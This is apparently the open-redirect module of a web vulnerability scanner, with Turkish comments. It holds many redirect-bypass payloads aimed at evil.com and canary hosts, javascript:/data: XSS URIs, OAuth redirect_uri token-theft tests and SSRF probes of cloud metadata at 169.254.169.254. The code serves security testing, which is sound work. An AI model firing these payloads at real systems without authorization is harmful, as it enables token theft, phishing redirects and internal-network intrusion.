"""
websecure.scanners.open_redirect
---------------------------------
Open Redirect zafiyet taraması.

Strateji:
  1. Crawler çıktısından redirect parametrelerini topla
  2. Her parametreye 30+ bypass payload'ı dene
  3. Yanıt Location header'ı veya JS redirect'i kontrol et
  4. WAF bypass: çeşitli encoding ve protocol tricks

Performans:
  - BaseScanner.run_parallel_probes() ile paralel HTTP istekleri (MAX_WORKERS=8)
  - Timeout: 4 saniye per-request
  - MAX_PROBE_REQUESTS: sonsuz döngü koruması
  - Per-path early exit: ilk bulgu sonrası o path atlanır
"""

from __future__ import annotations
import logging
import re
from concurrent.futures import TimeoutError as _FuturesTimeout
from concurrent.futures import as_completed
from typing import Any, Dict, List, Optional, Set, Tuple
from urllib.parse import parse_qs, quote, unquote, urlparse

import requests as _requests

from websecure.scanners.base import BaseScanner
from websecure.core.utils.helpers import strip_reflections
from websecure.core.payloads import load_external_payloads
from websecure.core.concurrency import ContextThreadPoolExecutor

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Sabitler
# ---------------------------------------------------------------------------
MAX_WORKERS        = 8    # paralel thread sayısı
REQUEST_TIMEOUT    = 4    # saniye per-request
MAX_PROBE_REQUESTS = 120  # probe fazında maksimum istek
PROBE_PHASE_TIMEOUT = 45  # saniye — toplam probe fazı için deadline

_CANARY = "evil.websecure.internal"

# Redirect parametresi isimleri (yaygın)
_REDIRECT_PARAMS = [
    "redirect", "redirect_url", "redirect_uri", "redirectUrl", "redirectUri",
    "return", "return_url", "returnUrl", "returnTo", "return_to",
    "next", "next_url", "nextUrl",
    "url", "goto", "go", "link", "target",
    "dest", "destination",
    "forward", "forward_url",
    "location", "loc",
    "callback", "callback_url", "callbackUrl",
    "out", "out_url",
    "jump", "jump_url",
    "continue", "continue_url",
    "redir", "rdr",
    "ref", "referer", "referrer",
    "from", "from_url",
    "path", "page",
    "site", "view",
    # O7b: juice-shop /redirect?to= — "to" yalnız _STRONG listesindeydi, adaylara
    # hiç girmiyordu (sona eklendi: _PROBE_PARAMS = ilk 15 değişmez).
    "to", "redirect_to", "redirectTo",
]

_PAYLOADS = [
    # Temel
    f"https://{_CANARY}",
    f"http://{_CANARY}",
    f"//{_CANARY}",
    f"//{_CANARY}/path",
    f"//{_CANARY}@target.com",
    # Çift slash
    f"///{_CANARY}",
    f"////{_CANARY}",
    # Backslash bypass
    f"/\\{_CANARY}",
    f"\\\\{_CANARY}",
    # URL encode
    f"https%3A%2F%2F{_CANARY}",
    f"%2F%2F{_CANARY}",
    f"%5C%5C{_CANARY}",
    # Double encode
    f"https%253A%252F%252F{_CANARY}",
    f"%252F%252F{_CANARY}",
    # @ bypass
    f"https://target.com@{_CANARY}",
    f"https://{_CANARY}%40target.com",
    # Subdomain bypass
    f"https://target.com.{_CANARY}",
    f"https://{_CANARY}?target.com",
    f"https://{_CANARY}#target.com",
    # Newline
    f"https://{_CANARY}%0d%0alocation:https://{_CANARY}",
    # Tab/space
    f"https://{_CANARY}%09",
    f" https://{_CANARY}",
    # Fragment bypass
    f"https://{_CANARY}#",
    # Null byte
    f"https://{_CANARY}%00",
    # Protocol-relative
    "//evil.com",
    "////evil.com",
    "/\\/evil.com",
    "\\\\evil.com",
    # JavaScript URI
    "javascript:alert(document.domain)",
    "javascript://%0aalert(1)",
    "JaVaScRiPt:alert(1)",
    # Data URI
    "data:text/html,<script>alert(1)</script>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    # Double encode
    "%2F%2Fevil.com",
    "%252F%252Fevil.com",
    "..%2F..%2Fevil.com",
    # Backslash tricks
    "/\\evil.com",
    "http:\\\\evil.com",
    # CRLF combo
    "evil.com%0d%0aLocation: https://evil.com",
    # Unicode homograph
    "https://еvil.com",  # Cyrillic 'е'
    # IDN bypass
    "https://xn--vil-kva.com",
    # Meta refresh via redirect chain
    "https://evil.com/%09",
    "https://evil.com/%2F",
]

def _load_redirect_payloads() -> List[str]:
    """open_redirect.txt'i yükle — attacker.com ve benzerlerini _CANARY ile değiştir."""
    seen = set(_PAYLOADS)
    _PLACEHOLDER_DOMAINS = ("attacker.com", "evil.com", "x.com", "burpcollaborator.net", "oastify.com")
    extra: List[str] = []
    for line in load_external_payloads("open_redirect"):
        if not line:
            continue
        for ph in _PLACEHOLDER_DOMAINS:
            if ph in line:
                line = line.replace(ph, _CANARY)
                break
        if line not in seen:
            seen.add(line)
            extra.append(line)
    return extra

_PAYLOADS = _PAYLOADS + _load_redirect_payloads()

# Probe edilecek endpoint path'leri
_PROBE_PATHS = [
    "/login", "/logout", "/signin", "/signout",
    "/redirect", "/go", "/out", "/link",
    "/oauth/callback", "/sso/callback",
    "/", "",
]

_PROBE_PARAMS   = _REDIRECT_PARAMS[:15]  # ilk 15 (en yaygın)
_PROBE_PAYLOADS = _PAYLOADS[:20]         # ilk 20 (tüm temel bypass varyantları)


# ---------------------------------------------------------------------------
# Yardımcı fonksiyonlar
# ---------------------------------------------------------------------------

_BODY_REDIRECT_PATTERNS = (
    rf'location\s*=\s*["\']?[^"\']*{re.escape(_CANARY)}',
    rf'location\.href\s*=\s*["\'][^"\']*{re.escape(_CANARY)}',
    rf'window\.location\s*=\s*["\'][^"\']*{re.escape(_CANARY)}',
    rf'<meta[^>]+http-equiv=["\']?refresh["\']?[^>]+{re.escape(_CANARY)}',
    rf'url\s*=\s*["\'][^"\']*{re.escape(_CANARY)}',
)


def _is_open_redirect(response, payload: str) -> bool:
    location = response.headers.get("Location", "") or response.headers.get("location", "")
    if location and _CANARY in location:
        return True

    refresh = response.headers.get("Refresh", "") or response.headers.get("refresh", "")
    if refresh and _CANARY in refresh:
        return True

    try:
        body = response.text[:6000]
    except (AttributeError, UnicodeDecodeError) as exc:
        logger.debug(f"[OpenRedirect] Body decode failed: {exc!r}")
        return False

    if _CANARY not in body:
        return False
    # Payload'ın KENDİSİ yönlendirme ifadesi içeriyorsa (javascript:window.location=
    # '…canary'), gövdedeki eşleşme yalnız onun yansıması olabilir → yansımayı çıkarıp
    # öyle bak. Sabit Location'lı sayfa payload'ı <p> içine yansıtınca sahte High
    # üretiyordu. Payload düz URL ise (https://canary) sunucunun onu kendi
    # window.location = "…" ifadesine yazması GERÇEK kanıttır → ham gövdeye bakılır.
    if any(re.search(p, payload or "", re.IGNORECASE) for p in _BODY_REDIRECT_PATTERNS):
        body = strip_reflections(body, payload)
    return any(re.search(p, body, re.IGNORECASE) for p in _BODY_REDIRECT_PATTERNS)


def _allowlist_bypass_payloads(original: str) -> List[str]:
    """Parametrenin MEVCUT değeri izinli bir mutlak URL ise (``to=https://github.com/x``)
    onu canary'ye giden bir URL'nin İÇİNE gömen varyantlar. ``includes()``/önek/sonek
    denetimli izin listeleri bunlarla delinir; genel payload'lar izinli değeri
    taşımadığı için 406/400 ile reddedilir (O7b: juice-shop allowlist bypass kaçtı).
    Her varyantta canary HOST konumundadır → Location'da görünmesi gerçek yönlendirmedir."""
    orig = (original or "").strip()
    pu = urlparse(orig)
    if pu.scheme not in ("http", "https") or not pu.netloc:
        return []
    host = pu.hostname or ""
    out = [
        f"https://{_CANARY}/?x={orig}",
        f"https://{_CANARY}/#{orig}",
        f"https://{_CANARY}/{orig}",
    ]
    if host:
        out += [f"https://{host}@{_CANARY}/", f"https://{host}.{_CANARY}/"]
    return out


def _find_redirect_params(url: str) -> List[str]:
    parsed = urlparse(url)
    if not parsed.query:
        return []
    params = parse_qs(parsed.query, keep_blank_values=True)
    return [p for p in params if p.lower() in _REDIRECT_PARAMS]


_STRONG_REDIRECT_PARAMS = frozenset({
    "url", "redirect", "redirect_url", "redirect_uri", "redirecturl", "redirecturi",
    "redir", "next", "return", "returnurl", "return_url", "returnto", "return_to",
    "goto", "dest", "destination", "continue", "forward", "target", "out", "to",
    "callback", "callback_url", "success_url", "login_url", "logout_url", "r", "u",
})
_REDIRECT_PATH_HINTS = ("redirect", "redir", "goto", "out", "login", "logout", "auth", "sso", "callback", "jump", "link")


def _redirect_group_priority(path_key: str, param: str) -> Tuple[int, int]:
    """Küçük = önce. Güçlü yönlendirme parametre adı ve yönlendirme ipuçlu yol önde."""
    p = (param or "").lower()
    path = (path_key or "").lower()
    return (0 if p in _STRONG_REDIRECT_PARAMS else 1,
            0 if any(h in path for h in _REDIRECT_PATH_HINTS) else 1)


# ---------------------------------------------------------------------------
# Ana scanner — BaseScanner'dan türetildi (FAZ 3.2)
# ---------------------------------------------------------------------------

class OpenRedirectScanner(BaseScanner):
    """
    Open Redirect taraması.
    - Crawler URL'lerinde redirect parametresi arar
    - Yaygın probe endpoint'lerini paralel test eder
    - BaseScanner.run_parallel_probes() ile hızlı, sonsuz döngü korumalı
    - BaseScanner.report_finding() ile merkezi raporlama
    """

    name = "open_redirect"
    phase = "offensive"

    def __init__(self, session=None, results: Dict = None, debug: bool = False,
                 timeout: int = REQUEST_TIMEOUT):
        super().__init__(session, results, debug)
        self.timeout = timeout

    def run(self, target: str, **kwargs) -> None:
        """BaseScanner interface — delegates to scan()."""
        urls = kwargs.get("urls") or kwargs.get("endpoints") or []
        self.scan(target, urls=urls)
        # Advanced prober — protocol-relative, JS-URI, unicode, IDN payloads
        adv = AdvancedRedirectProber(session=self.session, results=self.results)
        adv.run(target, **kwargs)
        # Adim8 chains — OAuth theft + SSRF chain
        try:
            adim8 = OpenRedirectAdim8Scanner(session=self.session, results=self.results)
            adim8.run(target, **kwargs)
        except Exception as exc:
            logger.debug("[OpenRedirect] Adim8 chain error: %s", exc)

    def _probe_task(self, task: Tuple) -> Optional[Dict[str, Any]]:
        """Tek bir (test_url, param, payload, origin_url) kombinasyonunu test eder."""
        test_url, param, payload, origin_url = task
        try:
            resp = self.session.get(
                test_url,
                timeout=self.timeout,
                allow_redirects=False,
                verify=False,
            )
            if _is_open_redirect(resp, payload):
                return {
                    "vuln_type": "Open Redirect",
                    "url": origin_url,
                    "param": param,
                    "payload": payload,
                    "severity": "High",
                    "evidence": f"Param '{param}' ile '{payload}' redirect tetikledi",
                    "extra": {
                        "test_url": test_url,
                        "status_code": resp.status_code,
                        "location": resp.headers.get("Location", ""),
                        "cwe": "CWE-601",
                        "owasp": "A01:2021",
                    },
                }
        except _requests.exceptions.Timeout as exc:
            logger.debug(f"[OpenRedirect] Probe timed out for {test_url}: {exc!r}")
        except _requests.exceptions.ConnectionError as exc:
            logger.debug(f"[OpenRedirect] Probe connection error for {test_url}: {exc!r}")
        except _requests.exceptions.RequestException as exc:
            logger.warning(f"[OpenRedirect] Probe request failed for {test_url}: {exc!r}")
        return None

    def scan(self, base_url: str, urls: Optional[List[str]] = None) -> List[Dict[str, Any]]:
        """
        Tam Open Redirect taraması. BaseScanner.run() tarafından çağrılır.
        Bulgular hem merkezi raporlamaya (self.report_finding) hem de dönüş değerine eklenir.
        """
        try:
            import urllib3
            urllib3.disable_warnings()
        except ImportError:
            pass

        findings: List[Dict[str, Any]] = []
        tested: Set[str] = set()
        parsed_base = urlparse(base_url)
        origin = f"{parsed_base.scheme}://{parsed_base.netloc}"

        # -- 1. HEDEF + crawler URL'lerindeki redirect parametrelerini paralel test et --
        # FIX: Hedefin KENDİ redirect param'ları (örn. /redirect?url=...) de canary
        # yöntemiyle test edilmeli. Aksi halde hedef yalnız uydurma probe path'lerine
        # kalır; MAX_PROBE_REQUESTS bütçesi ilk path'te (/login: 15 param × 20 payload
        # = 300 > 120) dolduğundan /redirect probe fazında HİÇ denenmez → gerçek open
        # redirect yalnız FP-üreten chain dallarına kalırdı.
        # (yol, param) başına TEK grup: /redirect?url=/home ile /redirect?url=test
        # aynı enjeksiyon noktasıdır. Grup ilk doğrulanan payload'da durur — eskiden
        # her başarılı payload ayrı bulgu oluyordu (tek açık için ~180 rapor/istek).
        groups: Dict[Tuple[str, str], List[Tuple]] = {}
        candidate_urls = [base_url] + [u for u in (urls or []) if u != base_url]
        for url in candidate_urls:
            pu = urlparse(url)
            for param in _find_redirect_params(url):
                gkey = (f"{pu.netloc}{pu.path}", param)
                if gkey in groups:
                    continue
                groups[gkey] = []
                _orig = (parse_qs(pu.query, keep_blank_values=True).get(param) or [""])[0]
                for payload in _allowlist_bypass_payloads(_orig) + _PAYLOADS:
                    tested.add(f"{url}|{param}|{payload}")
                    test_url = self.inject_param(url, param, payload)
                    groups[gkey].append((test_url, param, payload, url))

        reported: Set[Tuple[str, str]] = set()   # bulgu VERMİŞ (yol, param) grupları
        # Öncelik + iki geçiş: eskiden gruplar keşif sırasıyla ve HER BİRİ tüm
        # payload listesiyle (~220) sırayla deneniyordu → zayıf adaylar (/?page=)
        # faz bütçesini tüketip asıl /redirect?url= grubuna hiç sıra gelmiyordu
        # (e2e'de gerçek open redirect kaçtı). Şimdi güçlü yönlendirme adları/yolları
        # önde; 1. geçiş her gruba çekirdek bypass setini (_PROBE_PAYLOADS kadar),
        # 2. geçiş yalnız bulgu vermemiş gruplara kalan payload'ları gönderir.
        ordered = sorted(groups.items(), key=lambda kv: _redirect_group_priority(*kv[0]))
        core_n = len(_PROBE_PAYLOADS)
        for phase_slice in (slice(0, core_n), slice(core_n, None)):
            for gkey, tasks in ordered:
                if gkey in reported or not tasks[phase_slice]:
                    continue
                hits = self.run_parallel_probes(
                    self._probe_task, tasks[phase_slice],
                    max_workers=MAX_WORKERS, stop_on_first=True,
                )
                if hits:
                    reported.add(gkey)
                for hit in hits[:1]:
                    extra = hit.pop("extra", None)
                    self.report_finding(**hit, extra=extra)
                    findings.append(hit)
                    logger.info(f"[OpenRedirect] BULUNDU: {hit['url']} param={hit['param']}")

        # -- 2. Probe endpoint'leri paralel test et (MAX_PROBE_REQUESTS ile kısıtlı) --
        probe_tasks: List[Tuple] = []
        for path in _PROBE_PATHS:
            probe_url = origin + path
            for param in _PROBE_PARAMS:
                for payload in _PROBE_PAYLOADS:
                    key = f"{probe_url}|{param}|{payload}"
                    if key not in tested:
                        tested.add(key)
                        # safe="%" preserves existing percent-encoding in pre-encoded payloads
                        test_url = f"{probe_url}?{param}={quote(payload, safe='%')}"
                        probe_tasks.append((test_url, param, payload, probe_url))
                    if len(probe_tasks) >= MAX_PROBE_REQUESTS:
                        break
                if len(probe_tasks) >= MAX_PROBE_REQUESTS:
                    break
            if len(probe_tasks) >= MAX_PROBE_REQUESTS:
                break

        logger.info(
            f"[OpenRedirect] {len(probe_tasks)} probe isteği paralel gönderiliyor "
            f"(timeout={PROBE_PHASE_TIMEOUT}s)..."
        )

        # Probe fazı: ThreadPoolExecutor directly (PROBE_PHASE_TIMEOUT gerektiriyor)
        with ContextThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
            futures = {
                pool.submit(self._probe_task, task): task
                for task in probe_tasks
            }
            try:
                for f in as_completed(futures, timeout=PROBE_PHASE_TIMEOUT):
                    result = f.result()
                    rkey = (urlparse(result["url"]).netloc + urlparse(result["url"]).path,
                            result["param"]) if result else None
                    if result and rkey not in reported:
                        reported.add(rkey)
                        extra = result.pop("extra", None)
                        self.report_finding(**result, extra=extra)
                        findings.append(result)
                        logger.info(
                            f"[OpenRedirect] BULUNDU (probe): "
                            f"{result['url']} param={result['param']}"
                        )
            except _FuturesTimeout:
                logger.info(
                    "[OpenRedirect] Probe fazı zaman aşımı — mevcut bulgularla devam ediliyor"
                )

        logger.info(f"[OpenRedirect] Tamamlandı: {len(findings)} bulgu")
        return findings


# ---------------------------------------------------------------------------
# AdvancedRedirectProber — protocol-relative / JS-URI / Data-URI / unicode
# ---------------------------------------------------------------------------

_ADV_PARAMS = [
    "url", "next", "redirect", "goto", "dest", "destination",
    "rurl", "redirect_uri", "redirect_url", "return", "returnTo",
    "return_path", "checkout_url", "continue", "target", "view",
]

_ADV_PAYLOADS = [
    # Protocol-relative
    "//evil.com",
    "////evil.com",
    "/\\/evil.com",
    "\\\\evil.com",
    # JavaScript URI
    "javascript:alert(document.domain)",
    "javascript://%0aalert(1)",
    "JaVaScRiPt:alert(1)",
    # Data URI
    "data:text/html,<script>alert(1)</script>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    # Double encode
    "%2F%2Fevil.com",
    "%252F%252Fevil.com",
    "..%2F..%2Fevil.com",
    # Backslash tricks
    "/\\evil.com",
    "http:\\\\evil.com",
    # CRLF combo
    "evil.com%0d%0aLocation: https://evil.com",
    # Unicode homograph
    "https://еvil.com",  # Cyrillic 'е'
    # IDN bypass
    "https://xn--vil-kva.com",
    # Meta refresh via redirect chain
    "https://evil.com/%09",
    "https://evil.com/%2F",
]

_REDIRECT_STATUS_CODES = {301, 302, 303, 307, 308}


class AdvancedRedirectProber(BaseScanner):
    """
    Protocol-relative, JavaScript URI, Data URI, unicode homograph ve IDN
    bypass payload'larını her yaygın redirect parametresine uygular.

    Severity:
      - Location header'ında evil.com → High (Confirmed)
      - JavaScript / Data URI payload → Critical (XSS zinciri)
    """

    name = "open_redirect_advanced"

    def run(self, target: str, **kwargs) -> List[Dict[str, Any]]:
        findings: List[Dict[str, Any]] = []

        # Scope: probe ONLY the target the caller handed us. Previously this also
        # appended invented paths (/login, /redirect, /go, /out, /) to EVERY scan,
        # so a request to audit /safe_redirect silently also hit /redirect — in the
        # benchmark that bled a genuine /redirect hit onto the safe endpoint and
        # was scored as a false positive. Real redirect endpoints are supplied by
        # the discovery phase, not invented here. (madde 5: çalışmaması gereken
        # yerde çalışıyordu.)
        probe_urls = [target]

        for probe_url in probe_urls:
            for param in _ADV_PARAMS:
                for payload in _ADV_PAYLOADS:
                    test_url = f"{probe_url}{'&' if '?' in probe_url else '?'}{param}={quote(payload, safe='%:/')}"
                    finding = self._probe(test_url, param, payload)
                    if finding:
                        self.report_finding(**finding)
                        findings.append(finding)
                        logger.info(
                            "[AdvancedRedirectProber] BULUNDU: %s param=%s payload=%r",
                            probe_url, param, payload,
                        )
                        break  # per-param early exit on first hit
        return findings

    def _probe(self, test_url: str, param: str, payload: str) -> Optional[Dict[str, Any]]:
        try:
            resp = self.session.get(
                test_url,
                timeout=REQUEST_TIMEOUT,
                allow_redirects=False,
                verify=False,
            )
        except _requests.exceptions.RequestException as exc:
            logger.debug("[AdvancedRedirectProber] Request failed: %r", exc)
            return None

        location = resp.headers.get("Location", "") or resp.headers.get("location", "")
        status_ok = resp.status_code in _REDIRECT_STATUS_CODES

        # JS / Data URI → Critical (XSS chain)
        payload_lower = payload.lower()
        if (payload_lower.startswith("javascript:") or payload_lower.startswith("data:")):
            # Strict: it is only an open-redirect-to-XSS if the server actually
            # set the redirect TARGET to the dangerous URI. Previously any 3xx
            # with any Location qualified, so a benign internal redirect (or a
            # blocked request that still 302'd elsewhere) was reported Critical.
            loc_norm = unquote(location or "").strip().lower()
            target_is_dangerous = (
                loc_norm.startswith("javascript:") or loc_norm.startswith("data:")
            )
            if status_ok and location and target_is_dangerous:
                return {
                    "vuln_type": "Open Redirect (XSS Chain — JS/Data URI)",
                    "url": test_url,
                    "param": param,
                    "payload": payload,
                    "severity": "Critical",
                    "description": (
                        f"Redirect param '{param}' accepted a JavaScript/Data URI payload. "
                        "This can be chained into XSS."
                    ),
                    "extra": {
                        "status_code": resp.status_code,
                        "location": location,
                        "cwe": "CWE-601",
                        "owasp": "A01:2021",
                    },
                }

        # evil.com in Location → Confirmed High
        if status_ok and location and "evil.com" in location.lower():
            return {
                "vuln_type": "Open Redirect (Confirmed)",
                "url": test_url,
                "param": param,
                "payload": payload,
                "severity": "High",
                "description": (
                    f"Redirect param '{param}' caused server to redirect to evil.com. "
                    "Open redirect confirmed."
                ),
                "extra": {
                    "status_code": resp.status_code,
                    "location": location,
                    "cwe": "CWE-601",
                    "owasp": "A01:2021",
                },
            }
        return None


# ---------------------------------------------------------------------------
# Plugin API
# ---------------------------------------------------------------------------

def run(target: str, cfg: Optional[Dict[str, Any]] = None, session=None,
        urls: Optional[List[str]] = None, results=None, **kwargs) -> List[Dict[str, Any]]:
    cfg = cfg or {}
    or_cfg = cfg.get("open_redirect", {}) if isinstance(cfg, dict) else {}
    timeout = int(or_cfg.get("timeout", REQUEST_TIMEOUT))
    _results = results if results is not None else {}
    scanner = OpenRedirectScanner(session=session, results=_results, timeout=timeout)
    # scanner.run() calls scan() + AdvancedRedirectProber + OpenRedirectAdim8Scanner chains
    scanner.run(target, urls=urls, **kwargs)
    # Aggregate all findings from the results bucket
    return _results.get("open_redirect", [])

# ============================================================================
# ADIM 8 — Open Redirect Zincirleri (SOLID Siniflar)
# OpenRedirectOAuthTheftChain, OpenRedirectSSRFChain, OpenRedirectAdim8Scanner
# ============================================================================
import urllib.parse

_or_logger = logging.getLogger(__name__ + ".adim8")

_EVIL_HOST  = "evil-wsp.invalid"
_OOB_HOST   = "oob-wsp.invalid"

_OAUTH_PATHS = [
    "/oauth/authorize", "/oauth2/authorize", "/auth/oauth",
    "/connect/authorize", "/openid/authorize",
]

_SSRF_INTERNAL = [
    "http://169.254.169.254/latest/meta-data/",
    "http://127.0.0.1/",
    "http://127.0.0.1:8080/",
    "http://localhost/",
]

_OAUTH_THEFT_PAYLOADS = [
    "https://{evil}",
    "https://{evil}/callback",
    "//{evil}",
    "https://{legit}@{evil}",
    "https://{legit}.{evil}",
    "https://{evil}?client_id=legit",
    "\thttps://{evil}",
]


# ===========================================================================
# OpenRedirectOAuthTheftChain
# ===========================================================================
class OpenRedirectOAuthTheftChain(BaseScanner):
    """
    Open Redirect -> OAuth token theft zinciri:
    1. OAuth authorization endpoint'te redirect_uri bypass
    2. Auth code / access_token Location header'a inject edilirse hedef -> attacker
    3. State CSRF ile birlikte exploit zinciri
    """
    name = "open_redirect_oauth"

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []
        parsed  = urllib.parse.urlparse(target)
        legit   = parsed.netloc or "app.example.com"

        # 1. Discover OAuth endpoints
        oauth_eps = self._find_oauth_endpoints(target)

        # 2. Test redirect_uri bypass on each
        for ep_url in oauth_eps:
            for tpl in _OAUTH_THEFT_PAYLOADS:
                evil_uri = tpl.format(evil=_EVIL_HOST, legit=legit)
                test_url = self._inject_redirect_uri(ep_url, evil_uri)
                try:
                    resp = self.session.get(test_url, timeout=8, allow_redirects=False)
                    loc  = resp.headers.get("location", "")
                    # If redirect sends us to evil host with code/token
                    if _EVIL_HOST in loc:
                        code  = re.search(r"[?&]code=([^&]+)", loc)
                        token = re.search(r"[?&](access_token|token)=([^&]+)", loc)
                        results.append({
                            "vuln_type": "Open Redirect -> OAuth Token Theft",
                            "url": test_url, "severity": "Critical",
                            "description": (
                                f"OAuth redirect_uri bypass accepted: {evil_uri!r}. "
                                f"Authorization redirected to attacker host. "
                                + (f"Auth code: {code.group(1)[:8]}..." if code else "")
                                + ("Token leaked." if token else "")
                            ),
                            "evidence": {
                                "evil_uri": evil_uri,
                                "redirect_location": loc,
                                "auth_code_present": bool(code),
                                "token_present": bool(token),
                                "status": resp.status_code,
                            },
                        })
                        self.report_finding(**results[-1])
                        return results
                    # FP FIX: "3xx + Location'da 'error' yok" → High "Probable" dalı
                    # KALDIRILDI. OAuth authorize endpoint'i kimliksiz istekte normalde
                    # /login'e 302 döner — bu bir redirect_uri bypass DEĞİL, normal
                    # akıştır; her OAuth endpoint'inde sahte High üretiyordu. Gerçek bypass
                    # zaten yukarıdaki `_EVIL_HOST in loc` (Critical) dalıyla yakalanır.
                except Exception as exc:
                    _or_logger.debug("[OAuthTheft] %s", exc)

        # 3. Test regular redirect params on main app
        for param in _REDIRECT_PARAMS[:6]:
            for tpl in _OAUTH_THEFT_PAYLOADS[:3]:
                evil = tpl.format(evil=_EVIL_HOST, legit=legit)
                url  = target + ("&" if "?" in target else "?") + f"{param}={urllib.parse.quote(evil, safe=':/')}"
                try:
                    resp = self.session.get(url, timeout=8, allow_redirects=False)
                    loc  = resp.headers.get("location", "")
                    if _EVIL_HOST in loc:
                        results.append({
                            "vuln_type": "Open Redirect — Token Leakage via Param",
                            "url": url, "severity": "High",
                            "description": (
                                f"Open redirect via '{param}' param leads to {_EVIL_HOST}. "
                                "If used in OAuth/SAML flow, tokens may leak."
                            ),
                            "evidence": {"param": param, "evil": evil, "location": loc},
                        })
                        self.report_finding(**results[-1])
                        return results
                except Exception as exc:
                    _or_logger.debug("[OAuthParam] %s", exc)

        return results

    def _find_oauth_endpoints(self, base: str) -> List[str]:
        found = []
        for path in _OAUTH_PATHS:
            url = urllib.parse.urljoin(base.rstrip("/") + "/", path.lstrip("/"))
            try:
                r = self.session.get(url, timeout=5, allow_redirects=False)
                if self.path_exists(r):
                    found.append(url)
            except Exception as _fix_e:
                logger.debug(f"[scanners.open_redirect] {type(_fix_e).__name__}: {_fix_e!r}")
        return found or [base]

    def _inject_redirect_uri(self, endpoint: str, value: str) -> str:
        parsed = urllib.parse.urlparse(endpoint)
        pairs  = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        found  = False
        new    = []
        for k, v in pairs:
            if k.lower() in ("redirect_uri", "redirect_url", "callback"):
                new.append((k, value))
                found = True
            else:
                new.append((k, v))
        if not found:
            new += [("redirect_uri", value), ("response_type", "code"), ("client_id", "test")]
        return urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(new)))


# ===========================================================================
# OpenRedirectSSRFChain
# ===========================================================================
class OpenRedirectSSRFChain(BaseScanner):
    """
    Open Redirect -> SSRF gecis testi:
    Server-side redirect takibi yapan endpoint'lerde
    open redirect -> internal SSRF'e donusebilir.
    """
    name = "open_redirect_ssrf"

    def run(self, target: str, **kwargs) -> List[Dict]:
        results: List[Dict] = []

        # Find server-side fetching endpoints (url/src/fetch params)
        fetch_params = ["url", "src", "fetch", "proxy", "resource", "remote", "load"]

        # Baseline (FP guard): hedefi SSRF param'ı OLMADAN bir kez çek. "Internal
        # Service" dalı eskiden salt "non-HTML 200" ile High üretiyordu — uygulama
        # `url` param'ını YOK SAYIP normal (çoğu zaman JSON, non-HTML) yanıtını
        # döndürdüğünde bu sahte SSRF demekti. Param GERÇEKTEN bir şey getiriyorsa
        # yanıt baseline'dan FARKLI olmalı.
        base_body = ""
        try:
            _b = self.session.get(target, timeout=8, allow_redirects=True)
            base_body = getattr(_b, "text", "")[:2000]
        except Exception as _fix_e:
            logger.debug(f"[scanners.open_redirect] {type(_fix_e).__name__}: {_fix_e!r}")

        for ssrf_target in _SSRF_INTERNAL[:4]:
            for param in fetch_params:
                # Direct SSRF via redirect param
                url = target + ("&" if "?" in target else "?") + f"{param}={urllib.parse.quote(ssrf_target, safe=':/')}"
                try:
                    resp = self.session.get(url, timeout=10, allow_redirects=True)
                    body = getattr(resp, "text", "")[:2000]
                    if resp.status_code == 200 and re.search(
                        r"ami-|instanceId|accountId|iam|169\.254|metadata", body, re.I
                    ):
                        results.append({
                            "vuln_type": "Open Redirect -> SSRF (Cloud Metadata)",
                            "url": url, "severity": "Critical",
                            "description": (
                                f"Open redirect param '{param}' followed as SSRF to {ssrf_target}. "
                                "Cloud metadata accessible via server-side redirect follow."
                            ),
                            "evidence": {
                                "param": param, "ssrf_target": ssrf_target,
                                "status": resp.status_code, "body_snippet": body[:300],
                            },
                        })
                        self.report_finding(**results[-1])
                        return results
                    # Internal service response — yalnız baseline'dan FARKLIYSA (param
                    # gerçekten farklı içerik getiriyorsa); aksi halde param yok sayılmış
                    # demektir (FP). Ayrıca non-HTML + anlamlı gövde şartı korunur.
                    if resp.status_code == 200 and len(body) > 30 and \
                       not re.search(r"<html|<!doctype", body[:100], re.I) and \
                       body[:2000] != base_body:
                        results.append({
                            "vuln_type": "Open Redirect -> SSRF (Internal Service)",
                            "url": url, "severity": "High",
                            "description": (
                                f"Param '{param}' caused server to fetch {ssrf_target}; the response "
                                "differs from the no-param baseline (param is server-side followed). "
                                "Internal service response received."
                            ),
                            "evidence": {"param": param, "ssrf_target": ssrf_target,
                                         "status": resp.status_code, "body_len": len(body)},
                        })
                        self.report_finding(**results[-1])
                except Exception as exc:
                    _or_logger.debug("[ORSSRF] %s: %s", ssrf_target, exc)

        return results


# ===========================================================================
# OpenRedirectAdim8Scanner — Orchestrator
# ===========================================================================
class OpenRedirectAdim8Scanner(BaseScanner):
    """
    Adim 8 Open Redirect orchestrator:
    OAuthTheftChain + SSRFChain (orijinal OpenRedirectScanner ile birlikte calisir)
    """
    name = "open_redirect_adim8"

    def run(self, target: str, **kwargs) -> List[Dict]:
        all_results: List[Dict] = []
        chains = [
            OpenRedirectOAuthTheftChain(session=self.session, results=self.results),
            OpenRedirectSSRFChain(session=self.session, results=self.results),
        ]
        for chain in chains:
            try:
                res = chain.run(target, **kwargs)
                all_results.extend(res)
            except Exception as exc:
                _or_logger.warning("[ORAdim8] %s failed: %s", chain.name, exc)
        return all_results
